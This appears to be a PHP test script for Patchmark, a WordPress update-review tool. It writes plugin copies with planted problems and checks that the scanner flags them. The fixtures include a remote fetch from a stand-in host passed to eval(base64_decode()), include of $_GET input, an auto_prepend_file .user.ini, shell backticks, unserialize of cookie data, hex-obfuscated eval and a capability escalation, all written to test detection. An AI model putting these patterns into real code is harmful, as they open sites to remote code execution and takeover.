<?php
/**
 * Engine checks. Builds an installed and an uploaded copy of a small plugin in a temporary
 * folder (the uploaded one with planted problems), runs the review and checks what it finds.
 *
 * Run inside any WordPress with Patchmark active:
 *     wp eval-file tests/check.php
 *
 * The suspicious code is written at test time, so it never sits in the repository as PHP.
 *
 * @package Patchmark
 */

// phpcs:ignoreFile -- Test script.

use ClearanceClarence\Patchmark\CodeScan;
use ClearanceClarence\Patchmark\Integrity;
use ClearanceClarence\Patchmark\Markdown;
use ClearanceClarence\Patchmark\Package;
use ClearanceClarence\Patchmark\Report;

$pass = 0;
$fail = 0;
$t    = static function ( $name, $ok, $extra = '' ) use ( &$pass, &$fail ) {
	$ok ? ++$pass : ++$fail;
	echo ( $ok ? 'PASS  ' : 'FAIL  ' ) . $name . ( $ok || '' === $extra ? '' : "\n      " . print_r( $extra, true ) ) . "\n";
};

$root = trailingslashit( get_temp_dir() ) . 'patchmark-check-' . wp_generate_password( 6, false );
$put  = static function ( $base, $files ) {
	foreach ( $files as $rel => $body ) {
		wp_mkdir_p( dirname( "$base/$rel" ) );
		file_put_contents( "$base/$rel", $body );
	}
};

$header = static function ( $version, $author, $extra = '' ) {
	return "<?php\n/**\n * Plugin Name: Check Shop\n * Version: $version\n * Author: $author\n * Requires PHP: 7.4\n$extra */\nrequire __DIR__ . '/src/cart.php';\n";
};
$cart_v1 = "<?php\nnamespace CheckShop;\nclass Cart {\n\tpublic function add( \$id ) { do_action( 'check_shop_add', \$id ); }\n\tpublic function remove( \$id ) { do_action( 'check_shop_remove', \$id ); }\n\tprivate function secret() {}\n}\nfunction legacy() {}\n";
$cart_v2 = "<?php\nnamespace CheckShop;\nclass Cart {\n\tpublic function add( \$id ) { do_action( 'check_shop_add', \$id ); }\n\tpublic function clear() { do_action( 'check_shop_cleared' ); }\n\tprivate function other() {}\n}\nadd_action( 'rest_api_init', function () { register_rest_route( 'check/v1', '/cart/(?P<id>\\d+)', array() ); } );\n";

$put(
	"$root/installed/check-shop",
	array(
		'check-shop.php' => $header( '1.0.0', 'Kari' ),
		'src/cart.php'   => $cart_v1,
		'notes.txt'      => "one\ntwo\n",
		'style.css'      => "a { b: c; }\n",
		'readme.txt'     => "=== Check Shop ===\nStable tag: 1.0.0\n\n== Changelog ==\n\n= 1.0.0 =\n* First.\n",
	)
);
$put(
	"$root/upload/check-shop",
	array(
		'check-shop.php'    => $header( '1.1.0', 'Someone Else', " * Update URI: https://updates.example.net/check-shop\n" ),
		'src/cart.php'      => $cart_v2,
		'docs/notes.txt'    => "one\ntwo\n",
		'style.css'         => "a { b: c; }   \r\n",
		'src/sync.php'      => "<?php\n// A comment that says eval( and exec( is fine.\n\$db->exec( 'x' );\n\$x = wp_remote_get( 'https://cdn.example-bad.net/p' );\n" . 'eval( base64_decode( $x ) );' . "\n" . 'include $_GET["f"];' . "\n",
		'images/thumb.php'  => "<?php echo 1;\n",
		'.user.ini'         => "auto_prepend_file=x\n",
		'readme.txt'        => "=== Check Shop ===\nStable tag: 1.1.0\n\n== Changelog ==\n\n= 1.1.0 =\n* New `clear()`.\n\n= 1.0.1 =\n* Fix.\n\n= 1.0.0 =\n* First.\n\n== Upgrade Notice ==\n\n= 1.1.0 =\nRead this.\n",
	)
);

$r = Report::build( array( 'new' => "$root/upload/check-shop", 'old' => "$root/installed/check-shop", 'folder' => 'check-shop' ) );
$ids = wp_list_pluck( $r['findings'], 'severity', 'id' );
$by  = array();
foreach ( $r['files'] as $f ) {
	$by[ $f['path'] ] = $f;
}

$t( 'counts', array( 'added' => 3, 'removed' => 0, 'renamed' => 1, 'modified' => 3, 'whitespace' => 1, 'unchanged' => 0 ) == $r['counts'], $r['counts'] );
$t( 'rename detected', 'renamed' === $by['docs/notes.txt']['status'] && 'notes.txt' === $by['docs/notes.txt']['oldPath'] );
$t( 'whitespace-only detected', 'whitespace' === $by['style.css']['status'] );
$t( 'contents attached', isset( $by['src/cart.php']['old'], $by['src/cart.php']['new'] ) );
$t( 'author change', 'warn' === ( $ids['author'] ?? '' ) );
$t( 'update URI change', 'danger' === ( $ids['update-uri'] ?? '' ) );
$t( 'server config file', 'danger' === ( $ids['server-config'] ?? '' ) );
$t( 'PHP in asset folder', 'warn' === ( $ids['php-in-assets'] ?? '' ) );
$t( 'eval with decode', 'danger' === ( $ids['code-eval'] ?? '' ) );
$t( 'include from request', 'danger' === ( $ids['code-include_input'] ?? '' ) );
$t( 'new host', isset( $ids['hosts'] ) );
$t( 'method call named exec is not a shell command', ! isset( $ids['code-shell'] ) );
$t( 'removed API', array( 'CheckShop\\legacy' ) === ( (array) $r['api']['removed'] )['functions'] && array( 'CheckShop\\Cart::remove' ) === ( (array) $r['api']['removed'] )['methods'] );
$t( 'added API', array( 'CheckShop\\Cart::clear' ) === ( (array) $r['api']['added'] )['methods'] && array( '/check/v1/cart/(?P<id>\\d+)' ) === ( (array) $r['api']['added'] )['routes'] );
$t( 'private methods ignored', false === strpos( wp_json_encode( $r['api'] ), 'secret' ) );
$t( 'changelog between versions', array( '1.1.0', '1.0.1' ) === wp_list_pluck( $r['changelog']['entries'], 'version' ), $r['changelog'] );
$t( 'upgrade notice', 'Read this.' === $r['changelog']['notice'] );

// Downgrade: the entries given up come from the installed readme.
$down = Report::build( array( 'new' => "$root/installed/check-shop", 'old' => "$root/upload/check-shop", 'folder' => 'check-shop' ) );
$t( 'downgrade finding', isset( wp_list_pluck( $down['findings'], 'severity', 'id' )['downgrade'] ) );
$t( 'downgrade changelog', true === $down['changelog']['downgrade'] && array( '1.1.0', '1.0.1' ) === wp_list_pluck( $down['changelog']['entries'], 'version' ), $down['changelog'] );

// Identical copies.
$same = Report::build( array( 'new' => "$root/installed/check-shop", 'old' => "$root/installed/check-shop", 'folder' => 'check-shop' ) );
$t( 'identical copies', array() === $same['files'] && 5 === $same['counts']['unchanged'] );

// Scanner details.
$scan = CodeScan::scan( "<?php\n\$a = `id`;\n\\exec( 'ls' );\nunserialize( \$_COOKIE['x'] );\n", 'x.php' );
$t( 'backticks and namespaced exec', array( 2, 3 ) === $scan['signals']['shell'], $scan['signals'] );
$t( 'unserialize of input', array( 4 ) === $scan['signals']['unserialize_input'] );
$t( 'documentation hosts ignored', array() === CodeScan::hosts( 'see https://developer.wordpress.org/x and https://www.php.net/y' ) );


// More signals.
$ids  = static function ( $report ) {
	return wp_list_pluck( $report['findings'], 'id' );
};
$put( "$root/s1/sig", array( 'sig.php' => "<?php\n/**\n * Plugin Name: Sig\n * Version: 1.0\n */\n" ) );
$put(
	"$root/s2/sig",
	array(
		'sig.php'    => "<?php\n/**\n * Plugin Name: Sig\n * Version: 1.1\n */\n" .
			"wp_schedule_event( time(), 'hourly', 'sig_sync' );\n" .
			"\$sql = \"CREATE TABLE {\$wpdb->prefix}sig_log ( id int )\";\n" .
			"add_menu_page( 'Sig', 'Sig', 'manage_options', 'sig-admin', 'cb' );\n" .
			"get_role( 'editor' )->add_cap( 'manage_options' );\n" .
			"\$f = " . '"\x65\x76\x61\x6c\x28\x24\x5f\x50";' . "\n",
		'js/track.js' => "navigator.sendBeacon( '/collect', data );\n",
	)
);
$sig = Report::build( array( 'old' => "$root/s1/sig", 'new' => "$root/s2/sig", 'folder' => 'sig' ) );
$got = $ids( $sig );
foreach ( array( 'surface-cron', 'surface-tables', 'surface-admin_pages', 'code-capability', 'code-obfuscated', 'code-beacon' ) as $want ) {
	$t( "finding $want", in_array( $want, $got, true ), $got );
}
$added = (array) $sig['api']['added'];
$t( 'api added kinds', array( 'sig_sync' ) === $added['cron'] && array( 'sig_log' ) === $added['tables'] && array( 'sig-admin' ) === $added['admin_pages'] && array( 'manage_options' ) === $added['capabilities'], $added );

// Themes.
$put( "$root/t1/check-theme", array( 'style.css' => "/*\nTheme Name: Check Theme\nVersion: 1.0\nAuthor: Kari\n*/\n", 'index.php' => "<?php\n" ) );
$put( "$root/t2/check-theme", array( 'style.css' => "/*\nTheme Name: Check Theme\nVersion: 2.0\nAuthor: Kari\nTemplate: no-such-parent-theme\n*/\n", 'index.php' => "<?php\n" ) );
$theme = Report::build( array( 'type' => 'theme', 'old' => "$root/t1/check-theme", 'new' => "$root/t2/check-theme", 'folder' => 'check-theme' ) );
$t( 'theme versions from style.css', '1.0' === $theme['plugin']['oldVersion'] && '2.0' === $theme['plugin']['newVersion'], $theme['plugin'] );
$t( 'missing parent theme is serious', in_array( 'parent-missing', $ids( $theme ), true ), $ids( $theme ) );
$t( 'theme header rows', in_array( 'Template', wp_list_pluck( $theme['headers'], 'key' ), true ) );

// Modes and labels.
$int = Report::build( array( 'mode' => 'integrity', 'old' => "$root/installed/check-shop", 'new' => "$root/upload/check-shop", 'folder' => 'check-shop' ) );
$t( 'integrity labels', 'WordPress.org' === $int['labels']['old'] && 'Installed' === $int['labels']['new'] );
$t( 'integrity has no changelog', null === $int['changelog'] );
$t( 'integrity flags changed PHP', in_array( 'integrity-php', $ids( $int ), true ), $ids( $int ) );

// Checksums.
$sums = array();
foreach ( ( new Package( "$root/installed/check-shop" ) )->files() as $rel => $info ) {
	$sums[ $rel ] = array(
		'md5'    => array( $info['hash'] ),
		'sha256' => array(),
	);
}
$base = array_fill_keys( array( 'modified', 'added', 'missing' ), array() ) + array(
	'status'  => '',
	'checked' => 0,
	'more'    => 0,
);
$ok   = Integrity::compare( $base, $sums, new Package( "$root/installed/check-shop" ) );
$t( 'checksums match', 'ok' === $ok['status'] && count( $sums ) === $ok['checked'], $ok );
$sums['readme.txt']['md5'] = array( str_repeat( '0', 32 ) );
$sums['gone.php']          = array( 'md5' => array( 'x' ), 'sha256' => array() );
$put( "$root/installed/check-shop", array( 'new.php' => "<?php\n" ) );
$bad = Integrity::compare( $base, $sums, new Package( "$root/installed/check-shop" ) );
$t( 'checksums find modified, added and missing', 'changed' === $bad['status'] && array( 'readme.txt' ) === $bad['modified'] && array( 'new.php' ) === $bad['added'] && array( 'gone.php' ) === $bad['missing'], $bad );

// Markdown for WP-CLI.
$md = Markdown::report( $sig, true );
$t( 'markdown has findings and a diff', false !== strpos( $md, '## Findings' ) && false !== strpos( $md, "--- /dev/null\n+++ b/js/track.js\n@@ -0,0 +1 @@" ), $md );
$t( 'unified diff hunk', "@@ -1,3 +1,3 @@\n a\n-b\n+B\n c\n" === Markdown::unified( "a\nb\nc\n", "a\nB\nc\n" ), Markdown::unified( "a\nb\nc\n", "a\nB\nc\n" ) );

// The sample review.
$demo = ClearanceClarence\Patchmark\Demo::report();
$t( 'sample review builds and cleans up', is_array( $demo ) && ! empty( $demo['demo'] ) && count( $demo['files'] ) >= 20 && in_array( 'sample-shop/cart', (array) $demo['api']['added']->blocks ?? array(), true ) && ! preg_grep( '/patchmark-(?!check-)/', (array) glob( get_temp_dir() . 'patchmark-*' ) ), is_wp_error( $demo ) ? $demo->get_error_message() : $demo['counts'] );
$t( 'sample review has serious findings', in_array( 'update-uri', $ids( $demo ), true ) || 2 <= count( array_keys( wp_list_pluck( $demo['findings'], 'severity' ), 'danger', true ) ), $ids( $demo ) );

// Clean up.
require_once ABSPATH . 'wp-admin/includes/class-wp-filesystem-base.php';
require_once ABSPATH . 'wp-admin/includes/class-wp-filesystem-direct.php';
( new WP_Filesystem_Direct( null ) )->rmdir( $root, true );

echo "\n$pass passed, $fail failed\n";
